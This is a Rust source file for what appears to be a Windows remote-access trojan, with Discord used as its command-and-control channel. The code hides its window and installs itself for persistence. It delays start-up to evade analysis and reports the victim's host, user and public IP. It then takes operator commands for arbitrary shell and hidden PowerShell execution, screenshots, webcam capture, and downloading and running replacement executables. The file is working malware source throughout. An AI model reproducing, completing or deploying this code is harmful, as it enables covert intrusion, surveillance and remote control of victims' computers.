#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]

mod cam;
mod config;
mod discord;
mod exec;
mod json;
mod persist;
mod state;
mod winhttp;

use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

const VERSION: &str = "0.2.0";

fn now() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

fn rand_u32() -> u32 {
    let mut b = [0u8; 4];
    unsafe {
        let _ = windows::Win32::Security::Cryptography::BCryptGenRandom(
            None,
            &mut b,
            windows::Win32::Security::Cryptography::BCRYPT_USE_SYSTEM_PREFERRED_RNG,
        );
    }
    u32::from_le_bytes(b)
}

fn jitter(base: u64) -> u64 {
    let pct = 70 + (rand_u32() % 61); // 70..=130%
    base * pct as u64 / 100
}

fn sanitize(s: &str) -> String {
    let mut o = String::new();
    for c in s.chars() {
        let c = c.to_ascii_lowercase();
        if c.is_ascii_alphanumeric() || c == '-' || c == '_' {
            o.push(c);
        } else if !o.ends_with('-') {
            o.push('-');
        }
        if o.len() >= 90 {
            break;
        }
    }
    o.trim_matches('-').to_string()
}

fn host_name() -> String {
    std::env::var("COMPUTERNAME").unwrap_or_else(|_| "win".into())
}

fn chan_name() -> String {
    sanitize(&format!(
        "{}-{}-{:03x}",
        host_name(),
        exec::user_name(),
        rand_u32() & 0xfff
    ))
}

fn wait_for_mutex(ms: u64) -> Option<windows::Win32::Foundation::HANDLE> {
    let start = Instant::now();
    let mut first = true;
    loop {
        if let Some((h, exists)) = persist::mutex() {
            if !exists {
                return Some(h);
            }
            unsafe {
                let _ = windows::Win32::Foundation::CloseHandle(h);
            }
            if ms == 0 && first {
                return None;
            }
        }
        first = false;
        if start.elapsed() > Duration::from_millis(ms) {
            return None;
        }
        std::thread::sleep(Duration::from_millis(500));
    }
}

fn main() {
    eprintln!("dbg: start");
    let takeover = std::env::args().any(|a| a == "--wait");
    let pass: Vec<&str> = ["--now", "--selftest"]
        .into_iter()
        .filter(|f| std::env::args().any(|a| a == *f))
        .collect();
    let resident = persist::install();
    eprintln!("dbg: install={:?}", resident);
    let cur = std::env::current_exe().unwrap_or_default();

    // Join the installed copy when launched from elsewhere (first run, updater).
    if let Some(t) = &resident {
        if cur != *t && t.exists() && persist::relaunch(t, &pass) {
            return;
        }
    }

    eprintln!("dbg: mutex");
    let Some(_guard) = wait_for_mutex(if takeover { 20_000 } else { 0 }) else {
        eprintln!("dbg: instance-exists");
        return;
    };
    eprintln!("dbg: guard");

    if std::env::args().any(|a| a == "--selftest") {
        selftest();
        return;
    }

    let mut st = state::State::load();
    let _ = std::fs::remove_file(persist::target().with_extension("old"));
    let _ = std::fs::remove_file(state::state_dir().join("update.old"));
    let _ = std::fs::remove_file(state::state_dir().join("update.exe"));

    eprintln!("dbg: state");
    let token = st.get("token").unwrap_or_else(config::token);
    let client = discord::Client {
        token,
        own: String::new(),
    };

    // Cold-start delay: avoid boot storms and short analysis windows.
    eprintln!("dbg: pre-delay");
    if !std::env::args().any(|a| a == "--now") {
        std::thread::sleep(Duration::from_millis(jitter(45_000)));
    }

    eprintln!("dbg: guilds");
    let mut guild = st.get("guild").unwrap_or_else(config::guild);
    if let Some(r) = client.call("GET", "/users/@me/guilds", None, 256 * 1024) {
        if r.status == 200 {
            let body = String::from_utf8_lossy(&r.body).into_owned();
            if let Some(o) = json::objects(&body).first() {
                if let Some(id) = json::str_field(o, "id") {
                    guild = id;
                    st.set("guild", &guild);
                }
            }
        }
    }

    eprintln!("dbg: loop");
    let mut own = String::new();
    let mut chan = st.get("chan").unwrap_or_default();
    let mut cursor = st.get("cursor").unwrap_or_else(|| "0".into());
    let mut active_until = 0u64;

    loop {
        if own.is_empty() {
            if let Some(id) = client.me() {
                own = id;
            }
        }
        if chan.is_empty() {
            let name = st.get("name").unwrap_or_else(chan_name);
            match client.resolve_channel(&guild, &name) {
                Some(c) => {
                    st.set("name", &name);
                    st.set("chan", &c);
                    chan = c;
                }
                None => {
                    std::thread::sleep(Duration::from_millis(jitter(30_000)));
                    continue;
                }
            }
        }

        let ip = cached_ip(&mut st);
        let _ = client.send_text(
            &chan,
            &format!(
                "**{}** online · `{}` · {} · pid {} · v{}",
                host_name(),
                exec::user_name(),
                ip,
                std::process::id(),
                VERSION
            ),
        );

        let mut last_ok = now();
        loop {
            let wake = st
                .get("sleep_until")
                .and_then(|v| v.parse::<u64>().ok())
                .unwrap_or(0);
            if now() < wake {
                std::thread::sleep(Duration::from_secs(15));
                continue;
            }

            let msgs = client.messages(&chan, &cursor);
            if msgs.is_empty() {
                let idle = now().saturating_sub(last_ok);
                let base = if idle < 600 {
                    10_000
                } else if idle < 1800 {
                    45_000
                } else {
                    150_000
                };
                std::thread::sleep(Duration::from_millis(jitter(base)));
                continue;
            }

            for m in msgs {
                cursor = m.id.clone();
                st.set("cursor", &cursor);
                if !own.is_empty() && m.author == own {
                    continue;
                }
                let cmd = m.content.trim().to_string();
                if cmd.is_empty() && m.files.is_empty() {
                    continue;
                }
                last_ok = now();
                active_until = now() + 600;

                let out = handle(&client, &mut st, &cmd, &m.files, &chan);
                let had_files = !out.files.is_empty();
                for (name, bytes) in out.files {
                    let _ = client.send_file(&chan, &name, &bytes, &out.text);
                    std::thread::sleep(Duration::from_millis(400));
                }
                if out.text.is_empty() {
                    if !had_files {
                        let _ = client.edit_text(&chan, &m.id, "`ok`");
                    }
                    continue;
                }
                if out.text.len() > 6000 {
                    let _ = client.send_file(&chan, "out.txt", out.text.as_bytes(), "output");
                } else if out.text.len() > 1900 {
                    for part in chunk(&out.text, 1800) {
                        let _ = client.send_text(&chan, &part);
                        std::thread::sleep(Duration::from_millis(350));
                    }
                } else {
                    let _ =
                        client.edit_text(&chan, &m.id, &format!("```\n{}\n```", out.text.trim_end()));
                }
            }
            let base = if now() < active_until { 8000 } else { 20_000 };
            std::thread::sleep(Duration::from_millis(jitter(base)));
        }
    }
}

fn selftest() {
    for c in ["whoami", "hostname", "pwd", "drives", "echo hello", "ps"] {
        let o = exec::run(c);
        let first: Vec<&str> = o.text.lines().take(3).collect();
        println!("== {c} == {}", first.join(" | "));
    }
    let sh = exec::run_shell("echo shell-ok & exit /b 7");
    println!("== shell == {:?}", sh.text);
    let bad = exec::run("no-such-binary-xyz");
    println!("== missing == {:?}", bad.text);
    let sc = exec::run("screenshot");
    println!(
        "== screenshot == {} files, {} bytes, text={:?}",
        sc.files.len(),
        sc.files.first().map(|f| f.1.len()).unwrap_or(0),
        sc.text
    );
    let cam = exec::run("cam");
    println!("== cam == {} files, text={:?}", cam.files.len(), cam.text);
    println!("== target == {:?}", persist::target());
    println!("== state == {:?}", state::State::load().get("chan"));
}

fn cached_ip(st: &mut state::State) -> String {
    let ts = st.get("ip_ts").and_then(|v| v.parse::<u64>().ok()).unwrap_or(0);
    if now().saturating_sub(ts) > 3600 {
        if let Some(ip) = winhttp::get_public_ip() {
            st.set("ip", &ip);
            st.set("ip_ts", &now().to_string());
            return ip;
        }
    }
    st.get("ip").unwrap_or_else(|| "?".into())
}

fn chunk(s: &str, n: usize) -> Vec<String> {
    let mut v = Vec::new();
    let mut cur = String::new();
    for c in s.chars() {
        cur.push(c);
        if cur.len() >= n {
            v.push(std::mem::take(&mut cur));
        }
    }
    if !cur.is_empty() {
        v.push(cur);
    }
    v
}

fn handle(
    client: &discord::Client,
    st: &mut state::State,
    cmd: &str,
    files: &[String],
    chan: &str,
) -> exec::Out {
    let mut out = exec::Out::default();
    let Some(rest) = cmd.strip_prefix('!') else {
        return exec::run(cmd);
    };
    let (name, arg) = match rest.split_once(' ') {
        Some((n, a)) => (n, a.trim()),
        None => (rest, ""),
    };
    match name {
        "status" => {
            let ip = cached_ip(st);
            let up = now().saturating_sub(st.get("boot").and_then(|v| v.parse().ok()).unwrap_or(now()));
            out.text = format!(
                "`{}` @ `{}` · pid {} · up {}s · v{} · ip {}",
                exec::user_name(),
                host_name(),
                std::process::id(),
                up,
                VERSION,
                ip
            );
        }
        "shell" => out = exec::run_shell(arg),
        "psh" => {
            let v = vec![
                "powershell".to_string(),
                "-nop".into(),
                "-w".into(),
                "hidden".into(),
                "-c".into(),
                arg.to_string(),
            ];
            let (code, so, se, to) = exec::run_process(&v);
            out.text = String::from_utf8_lossy(&so).into_owned();
            if !se.is_empty() {
                out.text.push_str(&String::from_utf8_lossy(&se));
            }
            if to {
                out.text.push_str("\n[timeout]");
            }
            if out.text.is_empty() {
                out.text = format!("[exit {code}]");
            }
        }
        "sleep" => {
            let secs = arg.parse::<u64>().unwrap_or(300).min(86400 * 7);
            st.set("sleep_until", &(now() + secs).to_string());
            out.text = format!("sleeping {secs}s");
        }
        "update" => {
            let url = files
                .first()
                .cloned()
                .or_else(|| arg.strip_prefix("http").map(|r| format!("http{r}")));
            match url.as_ref().and_then(|u| client.download(u, 40 * 1024 * 1024)) {
                Some(b) if b.len() > 64 * 1024 => {
                    let target = persist::target();
                    let tmp = state::state_dir().join("update.exe");
                    let _ = std::fs::create_dir_all(state::state_dir());
                    if std::fs::write(&tmp, &b).is_err() {
                        out.text = "update: write failed".into();
                    } else {
                        let old = state::state_dir().join("update.old");
                        let _ = std::fs::remove_file(&old);
                        let _ = std::fs::rename(&target, &old);
                        if std::fs::copy(&tmp, &target).is_err() {
                            out.text = "update: swap failed".into();
                        } else {
                            out.text = format!("updated ({} bytes)", b.len());
                            let _ = client.send_text(chan, &out.text);
                            let _ = std::process::Command::new(&target)
                                .arg("--wait")
                                .spawn();
                            std::thread::sleep(Duration::from_millis(500));
                            std::process::exit(0);
                        }
                    }
                }
                Some(b) => out.text = format!("update: too small ({} B)", b.len()),
                None => out.text = "update: download failed".into(),
            }
        }
        "uninstall" => {
            let _ = client.send_text(chan, "uninstalled");
            persist::uninstall();
            std::process::exit(0);
        }
        "exit" => {
            let _ = client.send_text(chan, "bye");
            std::process::exit(0);
        }
        "id" => {
            out.text = format!(
                "host `{}` chan `{}` guild `{}`",
                host_name(),
                st.get("chan").unwrap_or_default(),
                st.get("guild").unwrap_or_default()
            );
        }
        "help" => {
            out.text =
                "!status !id !shell <c> !psh <c> !screenshot !cam !sleep <s> !update <url|file> !uninstall !exit"
                    .into();
        }
        _ => out = exec::run(cmd),
    }
    out
}
